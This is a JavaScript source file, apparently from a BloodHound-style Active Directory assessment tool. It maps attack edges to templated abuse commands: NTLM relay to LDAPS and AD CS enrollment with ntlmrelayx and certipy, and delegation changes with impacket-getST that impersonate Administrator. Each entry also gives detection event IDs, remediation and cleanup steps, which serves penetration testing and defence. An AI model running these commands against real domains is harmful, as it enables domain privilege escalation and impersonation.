    references: ["BloodHound CE Edge: CoerceAndRelayNTLMToLDAP"]
  },

  CoerceAndRelayNTLMToLDAPS: {
    category: "NTLM Relay",
    mitre: "T1187 / T1557.001 (Coerce over WebDAV and Relay to LDAPS)",
    summary: "The target runs WebClient and a DC does not require LDAPS channel binding (EPA), so a relayed HTTP authentication can bind over LDAPS and change the target's computer object.",
    linuxAbuse: (ctx) => relayToLDAP(ctx, "ldaps"),
    windowsAbuse: () =>
      `# Relay over WebDAV to LDAPS from Linux\n` +
      `Run the relay from Linux.`,
    opsec: "LDAPS bind from the attacker IP as the target's machine account, then Event ID 5136 on the computer object.",
    remediation: "Set LdapEnforceChannelBinding=2 on every DC and disable WebClient where it is not needed.",
    references: ["BloodHound CE Edge: CoerceAndRelayNTLMToLDAPS"]
  },

  CoerceAndRelayNTLMToADCS: {
    category: "NTLM Relay",
    mitre: "T1187 / T1649 (Coerce and Relay NTLM to AD CS Web Enrollment)",
    summary: "A CA in NTAuth accepts NTLM on web enrollment without EPA (ESC8) and the target can enroll in an authentication template there. Relaying the target's machine account yields a certificate for the target.",
    linuxAbuse: (ctx) =>
      `# Terminal 1: Start ADCS relay listener targeting the CA's web enrollment\n` +
      `impacket-ntlmrelayx -t http://<ca_host>/certsrv/certfnsh.asp -smb2support --adcs --template <Machine|DomainController>\n` +
      relayedCertLinux(ctx),
    windowsAbuse: ({ tgtName, tgtDom: dom }) =>
      `# Relay to AD CS from Linux, then come back here to log in\n` +
      `Run the relay from Linux.\n` +
      pfxLoginWindows(computerSam(tgtName), dom),
    opsec: "Certificate issued to the target's machine account from the attacker IP (Event ID 4886/4887 on the CA).",
    remediation: "Require EPA (or disable NTLM) on the CA web enrollment endpoints, or remove Web Enrollment.",
    references: ["BloodHound CE Edge: CoerceAndRelayNTLMToADCS", "SpecterOps Certified Pre-Owned: ESC8"]
  },

  CoerceAndRelayNTLMToADCSRPC: {
    category: "NTLM Relay",
    mitre: "T1187 / T1649 (Coerce and Relay NTLM to AD CS RPC Enrollment)",
    summary: "A CA in NTAuth accepts unencrypted RPC enrollment (ESC11) and the target can enroll in an authentication template there. Relaying the target's machine account over MS-ICPR yields a certificate for it.",
    linuxAbuse: (ctx) =>
      `# Terminal 1: Start RPC relay targeting the CA\n` +
      `certipy relay -target rpc://<ca_host> -ca '<CA name>' -template <Machine|DomainController>\n` +
      `# Or with Impacket\n` +
      `impacket-ntlmrelayx -t rpc://<ca_host> -rpc-mode ICPR -icpr-ca-name '<CA name>' -smb2support --template <Machine|DomainController>\n` +
      relayedCertLinux(ctx),
    windowsAbuse: ({ tgtName, tgtDom: dom }) =>
      `# Check CA InterfaceFlags for IF_ENFORCEENCRYPTICERTREQUEST\n` +
      `certutil -config "<CA>" -getreg CA\\InterfaceFlags\n` +
      `# Relay to the CA from Linux, then come back here to log in\n` +
      `Run the relay from Linux.\n` +
      pfxLoginWindows(computerSam(tgtName), dom),
    opsec: "Certificate issued to the target's machine account (Event ID 4886/4887) after RPC coercion traffic.",
    remediation: "Enable IF_ENFORCEENCRYPTICERTREQUEST on the CA and restart CertSvc.",
    references: ["BloodHound CE Edge: CoerceAndRelayNTLMToADCSRPC", "Certipy ESC11"]
  },

  WriteProperty: {
    category: "ACL Abuse",
    mitre: "T1098 (Targeted Attribute Write)",
    summary: "The principal can write one or more specific attributes of the target. What that allows depends on the attribute named in the evidence (for example member, servicePrincipalName, msDS-KeyCredentialLink or gPCFileSysPath).",
    linuxAbuse: ({ srcSam, tgtName, dom, dc }) =>
      `# Check which attribute the ACE covers (see the evidence), or list the attributes you can write under the target's DN:\n` +
      `bloodyAD -d ${dom} -u '${srcSam}' -p '<pass>' --host ${dc} get writable --detail | grep -i -A 20 '${stripDomain(tgtName)}'`,
    windowsAbuse: ({ tgtName }) =>
      `# Inspect WriteProperty ACEs on the target\n` +
      `Get-DomainObjectAcl -Identity '${stripDomain(tgtName)}' -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match 'WriteProperty' }`,
    opsec: "Attribute changes log Event ID 5136 on the target object.",
    remediation: "Remove the WriteProperty ACE, or scope it to an attribute that grants no control.",
    references: ["BloodHound CE: attribute write edges"]
  },

  SelfGrantDelegation: {
    category: "Delegation",
    mitre: "T1134 (S4U2Self / Constrained Delegation via Computer Control)",
    summary: "Full control over a non-DC computer object allows configuring msDS-AllowedToDelegateTo and TRUSTED_TO_AUTH_FOR_DELEGATION (or RBCD), impersonating Administrator against DC SPNs.",
    linuxAbuse: ({ srcSam, dom, dc }) =>
      `# Note the services in the list now: the next step replaces them\n` +
      `bloodyAD --host ${dc} -d ${dom} -u '${srcSam}' -p '<pass>' get object '${srcSam}' --attr msDS-AllowedToDelegateTo\n` +
      `# Configure Constrained Delegation on the computer and request an S4U ticket (writing msDS-AllowedToDelegateTo also needs SeEnableDelegationPrivilege on the DC)\n` +
      `bloodyAD --host ${dc} -d ${dom} -u '${srcSam}' -p '<pass>' set object '${srcSam}' msDS-AllowedToDelegateTo -v 'ldap/${dc}'\n` +
      `impacket-getST -spn 'ldap/${dc}' -impersonate Administrator '${dom}/${srcSam}'\n` +
      `# Cleanup: clear the list (add -v with each old service if there were any)\n` +
      `bloodyAD --host ${dc} -d ${dom} -u '${srcSam}' -p '<pass>' set object '${srcSam}' msDS-AllowedToDelegateTo`,
    windowsAbuse: ({ srcSam, dc }) =>
      `# Note what the computer has now\n` +
      `Get-ADComputer '${srcSam}' -Properties msDS-AllowedToDelegateTo,PrincipalsAllowedToDelegateToAccount\n` +
      `# Configure Constrained Delegation (writing msDS-AllowedToDelegateTo also needs SeEnableDelegationPrivilege on the DC)\n` +
      `Set-ADComputer '${srcSam}' -Add @{'msDS-AllowedToDelegateTo'='ldap/${dc}'}\n` +
      `# Or RBCD on the computer. This replaces the accounts that may delegate to it\n` +
      `Set-ADComputer '${srcSam}' -PrincipalsAllowedToDelegateToAccount (Get-ADComputer '<evilpc>')\n` +
      `# Cleanup after Constrained Delegation: take the service off the list, unless it was there before\n` +
      `Set-ADComputer '${srcSam}' -Remove @{'msDS-AllowedToDelegateTo'='ldap/${dc}'}\n` +
      `# Cleanup after RBCD: put the old list back (separate several accounts with commas)\n` +
      `Set-ADComputer '${srcSam}' -PrincipalsAllowedToDelegateToAccount '<old_account>'\n` +
      `# Or clear it, if the list was empty\n` +
      `Set-ADComputer '${srcSam}' -Clear msDS-AllowedToActOnBehalfOfOtherIdentity`,
    opsec: "Modifies computer UAC/delegation attributes (Event ID 4742 / 5136) followed by S4U2Self/S4U2Proxy TGS requests (Event ID 4769).",
    remediation: "Revoke WriteDacl/WriteOwner/GenericAll/GenericWrite on computer objects from non-Tier-0 principals.",
    references: ["BloodHound Constrained Delegation Abuse", "MITRE ATT&CK T1134"]
  }
};

// The Windows steps act as the account they run as, so say how to run them as the source.
function runAsWindows(base, { srcKind, srcSam, dom }, steps) {
  if (base.category !== "ACL Abuse" || (srcKind !== "User" && srcKind !== "Group") || /^#[^\n]*$/.test(steps)) return "";
  const user = `/user:${dom}\\${srcSam}`;
  return `# Not running as that account? Open a shell that uses it on the network, and run the rest there\n` +
    `runas /netonly ${srcSam.startsWith("<") ? `'${user}'` : user} powershell.exe\n`;
}

// Nobody knows the password of a computer or gMSA account, and each tool takes the hash its own way.
function hashNote(acct, what) {
  return `# ${acct} is ${what}, so log in with its NT hash in place of a password: -p ':<nt>' for bloodyAD, ` +
    `-H '<nt>' for NetExec, pywhisker, targetedKerberoast and gpb.py, -hashes ':<nt>' for Certipy and Impacket (and drop the password there).\n`;
}

export function getEdgeIntel({
  kind,
  srcName = "user",
  srcKind = "User",
  tgtName = "target",
  tgtKind = "Object",
  tgtDN = "",
  domain = "corp.local",
  tgtDomain = domain,
  dcHost = "",
  srcDcHost = dcHost,
  srcID = "",
  proof = "",
  poc = "",
  remediation = ""
}) {
  const dom = markName(commandSafe(domain || "corp.local")).toLowerCase();
  const tgtDom = markName(commandSafe(tgtDomain || domain || "corp.local")).toLowerCase();
  const server = (host) => host && !host.startsWith("<") ? markName(commandSafe(host)).toLowerCase() : NO_DC;
  const dc = server(dcHost);
  const safeSrc = commandSafe(srcName);
  const safeTgt = commandSafe(tgtName);
  // The account you authenticate as. A group cannot log in, so show a placeholder for a member you
  // control; a computer logs in as its machine account (NAME$), usually with its hash.
  const rawSam = samFromPrincipal(markName(safeSrc), "user");
  let srcSam = rawSam;
  let idNote = "";
  if (srcKind === "Group") {
    // Tagged spaces, so that the quotes a word needs go round the whole placeholder.
    srcSam = `<a member of ${rawSam}>`.replaceAll(" ", SPACE_TAG);
    idNote = `# ${stripDomain(srcName)} is a group. Run these as any account you control that is a member of it, and put that account where you see <a member of ${stripDomain(srcName)}>.\n`;
  } else if (srcKind === "Computer") {
    // markName first, like a user source, so a name with a space stays one quoted word.
    srcSam = computerSam(markName(safeSrc));
    idNote = hashNote(computerSam(safeSrc), "a computer account");
  } else if (srcKind === "GMSA") {
    srcSam = computerSam(markName(safeSrc));
    idNote = hashNote(computerSam(safeSrc), "a gMSA");
  }
  if (!["User", "Group", "Computer", "GMSA"].includes(srcKind)) {
    srcSam = "<user>";
    idNote = `# ${stripDomain(srcName)} is not an account, so nothing can log in as it. Put an account of your own where you see <user>.\n`;
  }
  // A DN that would need escaping stays a placeholder rather than being shown wrong.
  const rawDN = tgtDN && commandSafe(tgtDN) === tgtDN ? tgtDN : "";
  const tpl = kind === "ESC4" ? esc4Template({ srcKind, srcName, proof: String(proof || "") }) : "";
  const safeTpl = tpl === "<template>" ? tpl : commandSafe(tpl);
  const ctx = { kind, srcName: markName(safeSrc), srcSam, srcKind, tgtName: markName(safeTgt), tgtKind, tgtDN: markName(rawDN), rawDN, tplName: markName(safeTpl), dom, tgtDom, dc, homeDC: server(srcDcHost) };
  const renamed = safeSrc !== String(srcName || "") || safeTgt !== String(tgtName || "") || safeTpl !== tpl;
  const more = kind === "ESC4" ? commandSafe(esc4More(String(proof || ""))) : "";
  if (more) idNote += `# The steps use template ${safeTpl}. This account can also modify ${more}: put one of those in its place if you prefer.\n`;
  if (dom !== tgtDom && EDGE_INTEL[kind]?.category === "ACL Abuse" && ["User", "Group", "Computer", "GMSA"].includes(srcKind)) {
    const sid = /^S-1-5-21-[\d-]+$/.test(srcID) ? srcID : "<its SID>";
    idNote += `# ${stripDomain(safeSrc)} is in ${plain(dom)} and the target in ${plain(tgtDom)}. A tool looks names up in the target's domain, so give the SID ${sid} where a step writes ${stripDomain(safeSrc)} into the target.\n`;
  }
  const warn = (renamed ? "# Characters a shell would run were replaced with _ in the names below: check the real names first.\n" : "") + idNote;

  const base = EDGE_INTEL[kind] || {
    category: "Attack Relationship",
    mitre: "Privilege Escalation",
    summary: `${kind} privilege relationship from ${stripDomain(srcName)} toward ${stripDomain(tgtName)}.`,
    linuxAbuse: () => poc || `# Exploit ${kind} from ${srcSam}@${dom} targeting ${stripDomain(ctx.tgtName)}`,
    windowsAbuse: () => `Inspect ${kind} permissions on '${stripDomain(ctx.tgtName)}' via PowerView.`,
    opsec: "Monitor Directory Service ACL/attribute events (4662, 5136) and anomalous Kerberos service requests (4768, 4769).",
    remediation: remediation || `Restrict ${kind} relationship from ${stripDomain(srcName)} to ${stripDomain(tgtName)}.`,
    references: [`BloodHound CE Edge: ${kind}`]
  };

  let linuxCmd = typeof base.linuxAbuse === "function" ? base.linuxAbuse(ctx) : base.linuxAbuse;
  if (linuxCmd !== poc) linuxCmd = quoteNames(linuxCmd);
  const linuxSteps = linuxCmd;
  if (poc && EDGE_INTEL[kind]) {
    linuxCmd += `\n\n# Scan PoC note:\n# ${poc.replace(/\n/g, "\n# ")}`;
  }

  const windows = typeof base.windowsAbuse === "function" ? base.windowsAbuse(ctx) : base.windowsAbuse;
  const windowsSteps = quoteNames(runAsWindows(base, ctx, windows) + windows);

  return {
    category: base.category,
    mitre: base.mitre,
    // The commands alone, and the notes about them, for a panel that shows one step at a time.
    linuxSteps,
    windowsSteps,
    notes: warn.split("\n").filter(Boolean).map((l) => l.replace(/^#\s*/, "")),
    summary: proof ? `${base.summary}\n\nEvidence: ${proof}` : base.summary,
    baseSummary: base.summary,
    linuxAbuse: warn + linuxCmd,
    windowsAbuse: warn + windowsSteps,
    opsec: base.opsec,
    remediation: remediation || base.remediation,
    references: base.references || [],
    bhEdgeURL: bloodhoundEdgeURL(kind),
    bhEdgeHasPage: Boolean(BH_EDGE_SLUGS[kind])
  };
}
